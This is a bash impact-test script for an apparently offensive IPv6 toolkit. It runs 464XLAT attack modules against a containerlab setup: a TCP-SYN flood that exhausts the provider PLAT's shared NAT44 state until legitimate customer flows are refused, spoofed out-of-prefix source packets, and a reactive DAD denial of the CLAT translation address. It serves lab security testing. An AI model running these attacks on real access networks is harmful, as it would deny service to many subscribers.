#!/usr/bin/env bash
# ptjanus6 464XLAT IMPACT tests (RFC 6877 IPv4aaS on plain Linux - TWO tayga translators).
#
# A REAL 464XLAT chain: a customer CLAT (tayga stateless SIIT) translates an IPv4-only host's
# packets into IPv6 - delegated-prefix source, Pref64 destination - and forwards them across the
# access segment to the provider PLAT (tayga stateful NAT64 + iptables MASQUERADE/nf_conntrack).
#
# For each xlat464 module: snapshot the live translator state, fire the attack from the attacker
# node (which simulates the CLAT's on-wire output, sourced inside the delegated prefix), re-snapshot,
# and assert the documented success signal actually happened on the live chain. This proves effect
# on a real 464XLAT datapath - not just that the packet is well-formed.
#
# Usage (after `sudo clab deploy -t xlat464.clab.yml`):  sudo bash impact.sh
# Runtime ~2 min: scapy sends each frame on its own socket, so the plat-exhaust floods
# (hundreds-to-thousands of frames) dominate the wall time.
set -uo pipefail

LAB=ptjanus6-xlat464
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

# 464XLAT addressing (mirrors xlat464.clab.yml)
PREF64=64:ff9b::/96            # NAT64 translation prefix (RFC 6052 Well-Known Prefix)
PLAT_V6=2001:db8:64::1         # PLAT access-side IPv6 (attacker/CLAT next-hop toward the NAT64)
CLAT_V6=2001:db8:64::c1        # CLAT access-side IPv6
CLAT_PREFIX=2001:db8:c1a7::/64 # subscriber DELEGATED prefix the CLAT sources from
CLAT_XLAT=2001:db8:c1a7::1     # the CLAT's single translation address (= map of host4's 192.0.0.1)
HOST4_V4=192.0.0.1            # IPv4-only customer host behind the CLAT
SERVER_V4=100.64.0.1          # IPv4-only server past the PLAT's v4 uplink (CGN space)
MASQ_V4=100.64.0.254          # PLAT's public (MASQUERADE) uplink address

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# start a bounded tcpdump capture on a node; $1 node $2 iface $3 bpf $4 outfile $5 seconds
cap_start(){ local n=$1 ifc=$2 bpf=$3 out=$4 secs=$5
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -ln -i $ifc '$bpf' > $out 2>&1"; }

# `conntrack -L -f ipv4` is the shared NAT44 state the PLAT holds (the translated/MASQUERADE'd
# pool). grep -c prints the count but EXITS 1 at 0, so we pipe through `head -1` and default empty
# results via ${VAR:-0} in the callers.
ct_v4(){ onsh plat "conntrack -L -f ipv4 2>/dev/null | wc -l | head -1"; }

echo "== facts =="
PLAT_MAC=$(on plat cat /sys/class/net/eth1/address | tr -d '\r')
# Synthesise the NAT64 address of the v4 server with the toolkit's own embed_ipv4 (RFC 6052 /96).
SRV64=$(on attacker python3 -c "from ptjanus6.core import wire; print(wire.embed_ipv4('$PREF64','$SERVER_V4'))" | tr -d '\r')
echo "  PLAT ${PLAT_V6} (mac ${PLAT_MAC})  Pref64 ${PREF64}  CLAT ${CLAT_V6}  delegated ${CLAT_PREFIX}"
echo "  CLAT translation src ${CLAT_XLAT} (<- host4 ${HOST4_V4})   server4 ${SERVER_V4} -> NAT64 addr ${SRV64}   MASQUERADE ${MASQ_V4}"

echo "== (re)start BOTH tayga translators (PLAT NAT64 + CLAT SIIT) =="
# pkill -x matches the exact process name 'tayga' (NOT the sh wrapper whose command line also
# contains the string 'tayga -d' - matching that would self-kill the launcher before tayga starts).
on plat pkill -x tayga 2>/dev/null || true
on clat pkill -x tayga 2>/dev/null || true
sleep 1
onbg plat sh -c 'tayga -d -c /etc/tayga-plat.conf > /tmp/tayga-plat.log 2>&1'
onbg clat sh -c 'tayga -d -c /etc/tayga-clat.conf > /tmp/tayga-clat.log 2>&1'
sleep 2
echo "  PLAT tayga: $(onsh plat 'pgrep -x tayga | tr "\n" " "')  CLAT tayga: $(onsh clat 'pgrep -x tayga | tr "\n" " "')"
onsh plat "ip -6 route show 64:ff9b::/96 | sed 's/^/    plat: /'"
onsh clat "ip -6 route show 2001:db8:c1a7::/64 | sed 's/^/    clat: /'"

# ---------------------------------------------------------------- 0. baseline (full chain live)
# Confirm the END-TO-END IPv4aaS path works first: host4 (IPv4-only) -> CLAT (SIIT) -> access
# segment -> PLAT (NAT64) -> v4 uplink -> server4, and back. A clean baseline makes every attack
# delta meaningful against a known-good 464XLAT datapath.
echo "== baseline: host4 (IPv4-only ${HOST4_V4}) -> server4 ${SERVER_V4} end-to-end THROUGH CLAT+PLAT =="
onsh plat "conntrack -F 2>/dev/null"
on host4 ping -c1 -W2 "$SERVER_V4" >/dev/null 2>&1 || true   # warm ND/ARP along the chain
cap_start server4 eth1 "icmp" /tmp/base.cap 8
sleep 1
BASE_PING=$(on host4 ping -c3 -W3 "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
BASE_SRV=$(onsh server4 "grep -c '${MASQ_V4} > ${SERVER_V4}' /tmp/base.cap 2>/dev/null | head -1")
echo "  host4 ping received=${BASE_PING}/3 ; server4 saw ${BASE_SRV} doubly-translated echo(es) from ${MASQ_V4}"
onsh plat "conntrack -L -f ipv4 2>/dev/null | grep -E 'icmp' | head -1 | sed 's/^/    plat-ct: /'"
if [ "${BASE_PING:-0}" -ge 1 ] && [ "${BASE_SRV:-0}" -ge 1 ]; then
  ok "464XLAT chain live: host4's IPv4 was CLAT-SIIT'd to IPv6 (src ${CLAT_XLAT}), PLAT-NAT64'd + NAT44'd to server4, and round-tripped"
  BASE_OK=1
else no "baseline end-to-end chain did NOT work - fix the lab before trusting the attack deltas"; BASE_OK=0; fi

# ---------------------------------------------------------------- 1. xlat464-plat-exhaust (4 -> 3.1) HEADLINE
# The headline. Spray many translated IPv6 flows SOURCED IN THE DELEGATED PREFIX at the PLAT-
# synthesised destination 64:ff9b::<server4>. Each distinct delegated-prefix source -> a tayga
# dynamic-pool IPv4 -> a MASQUERADE/conntrack binding on the shared public IPv4. server4 silently
# drops the TCP (clab yml), so each flow leaves a HALF-OPEN (SYN_SENT) binding => the PROVIDER
# PLAT's shared NAT44 state climbs sharply - a single subscriber draining the whole-provider pool
# via the customer (CLAT) path.
echo "== xlat464-plat-exhaust (flood delegated-prefix-sourced flows -> PLAT shared NAT44 state) =="
onsh plat "conntrack -F 2>/dev/null"
BEFORE=$(ct_v4)
echo "  PLAT NAT44 (ipv4) conntrack entries BEFORE: ${BEFORE}"
on attacker $PT xlat464 plat-exhaust -i eth1 --attack --i-am-authorized \
   --target "$PREF64" --prefix "$PREF64" --v4-dst "$SERVER_V4" \
   --clat-prefix "$CLAT_PREFIX" --proto tcp-syn --dport 80 --num 1000 \
   --gateway "$PLAT_V6" --router-mac "$PLAT_MAC" -c 1 >/tmp/exhaust.log 2>&1
grep -iE 'attack:' /tmp/exhaust.log | head -1 | sed 's/^/    /' 2>/dev/null || true
AFTER=$(ct_v4)
echo "  PLAT NAT44 (ipv4) conntrack entries AFTER : ${AFTER}  (each = one CGN binding holding a port of the shared public IPv4 ${MASQ_V4})"
onsh plat "conntrack -L -f ipv4 -p tcp 2>/dev/null | head -1 | sed 's/^/    plat-ct: /'"
if [ "${AFTER:-0}" -gt 100 ] && [ "${AFTER:-0}" -gt $(( BEFORE + 100 )) ]; then
  ok "PLAT shared NAT44 state climbed sharply ${BEFORE}->${AFTER}: the provider's shared IPv4 port/state pool is exhausted via one subscriber's CLAT path"
else no "PLAT NAT44 state did not climb as expected (${BEFORE}->${AFTER})"; fi

# Demonstrate PROVIDER-WIDE subscriber DENIAL. nf_conntrack_max is NOT writable in the clab netns
# ("Invalid argument"), so - exactly as in the dslite/nat64 labs - we install an ARTIFICIAL iptables
# connlimit cap on the PLAT as a labelled stand-in for the RFC 6888 per-PLAT state budget, then show
# a fresh LEGIT customer flow (the end-to-end host4 path) is refused once the budget is drained.
echo "  -- demonstrate 'fresh legit customer flow refused' with an ARTIFICIAL state cap (stand-in; see note) --"
CAP=50
onsh plat "iptables -I FORWARD -m connlimit --connlimit-above ${CAP} --connlimit-mask 0 -j DROP; conntrack -F 2>/dev/null"
on attacker $PT xlat464 plat-exhaust -i eth1 --attack --i-am-authorized \
   --target "$PREF64" --prefix "$PREF64" --v4-dst "$SERVER_V4" \
   --clat-prefix "$CLAT_PREFIX" --proto tcp-syn --dport 80 --num 400 \
   --gateway "$PLAT_V6" --router-mac "$PLAT_MAC" -c 1 >/dev/null 2>&1
CAPPED=$(ct_v4)
cap_start server4 eth1 "icmp" /tmp/refused.cap 7
sleep 1
REF_PING=$(on host4 ping -c2 -W2 "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
REF_SRV=$(onsh server4 "grep -c '${MASQ_V4} > ${SERVER_V4}' /tmp/refused.cap 2>/dev/null | head -1")
echo "  with cap=${CAP}: PLAT state pinned at ${CAPPED}; fresh legit host4 flow received=${REF_PING}/2, server4 saw=${REF_SRV}"
if [ "${BASE_OK:-0}" -eq 1 ] && [ "${REF_PING:-1}" -eq 0 ] && [ "${REF_SRV:-1}" -eq 0 ]; then
  ok "a fresh legit customer (host4) flow is REFUSED once the PLAT state budget is exhausted (cap=${CAP} stand-in): provider-wide IPv4aaS DoS"
elif [ "${BASE_OK:-0}" -ne 1 ]; then
  no "cannot trust the refused-flow test: baseline end-to-end chain was not healthy"
else no "legit flow was not refused under the cap (received=${REF_PING}/2, server4=${REF_SRV})"; fi
onsh plat "iptables -D FORWARD -m connlimit --connlimit-above ${CAP} --connlimit-mask 0 -j DROP 2>/dev/null; conntrack -F 2>/dev/null"

# ---------------------------------------------------------------- 2. xlat464-clat-source-outside (4 indicator)
# Send ONE IPv6 packet toward the PLAT whose source is OUTSIDE the delegated prefix (the survey's
# CLAT anomaly). With no SAVI/BCP38 on the access segment, measure whether the PLAT accepts (and
# translates) or drops it - do NOT assume a drop. Evidence: the PLAT TUN (post-SIIT IPv4), server4
# (post-MASQUERADE), and a PLAT conntrack binding.
echo "== xlat464-clat-source-outside (source OUTSIDE delegated prefix -> test access ingress filtering) =="
onsh plat "conntrack -F 2>/dev/null"
BOGUS=2001:db8:bad::1
cap_start plat    nat64 "udp and port 53" /tmp/src-tun.cap 6
cap_start server4 eth1  "udp and port 53" /tmp/src-srv.cap 6
sleep 1
on attacker $PT xlat464 clat-source-outside -i eth1 --attack --i-am-authorized \
   --target "$PREF64" --prefix "$PREF64" --v4-dst "$SERVER_V4" --bogus-src "$BOGUS" \
   --gateway "$PLAT_V6" --router-mac "$PLAT_MAC" -c 1 >/tmp/source.log 2>&1
sleep 2.5
SRC_TUN=$(onsh plat    "grep -ac '192.168.*> ${SERVER_V4}.53' /tmp/src-tun.cap 2>/dev/null | head -1")
SRC_SRV=$(onsh server4 "grep -ac '${MASQ_V4}.* > ${SERVER_V4}.53' /tmp/src-srv.cap 2>/dev/null | head -1")
echo "  PLAT TUN translated the bogus-sourced pkt to IPv4 (-> ${SERVER_V4}.53): ${SRC_TUN}"
onsh plat "grep -a '53' /tmp/src-tun.cap 2>/dev/null | head -2 | sed 's/^/    tun: /'" || true
echo "  server4 received the (MASQUERADE'd) bogus-sourced flow: ${SRC_SRV}"
echo "  PLAT conntrack for the bogus flow:"
onsh plat "conntrack -L -f ipv4 2>/dev/null | grep 'dport=53' | head -1 | sed 's/^/    plat-ct: /'" || true
if [ "${SRC_SRV:-0}" -ge 1 ] || [ "${SRC_TUN:-0}" -ge 1 ]; then
  ok "source OUTSIDE the delegated prefix (${BOGUS}) was ACCEPTED + translated by the PLAT and reached server4 - NO ingress filtering (no SAVI/BCP38): a real finding, measured (not assumed)"
else
  echo "  [info] the bogus-sourced packet was NOT observed translated/forwarded - it appears DROPPED (ingress filtering present)"
  no "expected to measure a definite accept/drop; no evidence captured on TUN or server4"
fi

# ---------------------------------------------------------------- 3. xlat464-clat-dad-dos (6.3, reactive)
# The CLAT's translation-IPv6-address DAD denial. In THIS lab tayga puts the CLAT translation
# address (2001:db8:c1a7::1) on its point-to-point TUN, where there is no DAD - so the TUN-internal
# vector cannot fire (stated caveat). We therefore prove the GENERIC reactive DAD-denial MECHANISM
# against that same CLAT translation address on the MULTI-ACCESS link: a victim (the CLAT node)
# does DAD for 2001:db8:c1a7::1 (::-sourced NS), the reactive attack answers with a spoofed override
# NA, and the address goes dadfailed - i.e. a CLAT that (per RFC 6877 6.3) claims its single
# translation address on-link via ND cannot bring it up, losing IPv4aaS while native IPv6 survives.
echo "== xlat464-clat-dad-dos (reactive DAD denial of the CLAT translation address on the shared link) =="
echo "  [caveat] tayga's CLAT translation address lives on a point-to-point TUN (no DAD there);"
echo "           this proves the DAD-denial mechanism against that address on the multi-access link."
onbg attacker $PT xlat464 clat-dad-dos -i eth1 --attack --i-am-authorized \
   --target "$CLAT_PREFIX" --clat-addr "$CLAT_XLAT" -c 0 --timeout 18
sleep 2
# The CLAT attempts to claim its single translation address on the shared segment (a /128, so it
# does not perturb the working 2001:db8:c1a7::/64-via-TUN return route; removed again afterwards).
onsh clat "sysctl -w net.ipv6.conf.eth1.accept_dad=1 >/dev/null; sysctl -w net.ipv6.conf.eth1.dad_transmits=1 >/dev/null"
onsh clat "ip -6 addr del ${CLAT_XLAT}/128 dev eth1 2>/dev/null"
on clat ip -6 addr add "${CLAT_XLAT}/128" dev eth1
sleep 4
echo "  CLAT eth1 state for the translation address ${CLAT_XLAT}:"
onsh clat "ip -6 addr show dev eth1 | grep 'c1a7::1' | sed 's/^/    /'"
if onsh clat "ip -6 addr show dev eth1 | grep 'c1a7::1' | grep -qi dadfailed"; then
  ok "the CLAT translation address ${CLAT_XLAT} went DADFAILED: the CLAT cannot configure it -> IPv4aaS lost while native IPv6 survives (DAD-denial mechanism proven; TUN caveat noted)"
else
  echo "  [info] address did not reach dadfailed:"; onsh clat "ip -6 addr show dev eth1 | grep 'c1a7::1' | sed 's/^/    /'" || true
  no "CLAT translation address did not go dadfailed"
fi
onsh clat "ip -6 addr del ${CLAT_XLAT}/128 dev eth1 2>/dev/null" || true
on attacker pkill -f 'xlat464 clat-dad' 2>/dev/null || true

echo ""
echo "==================== 464XLAT IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
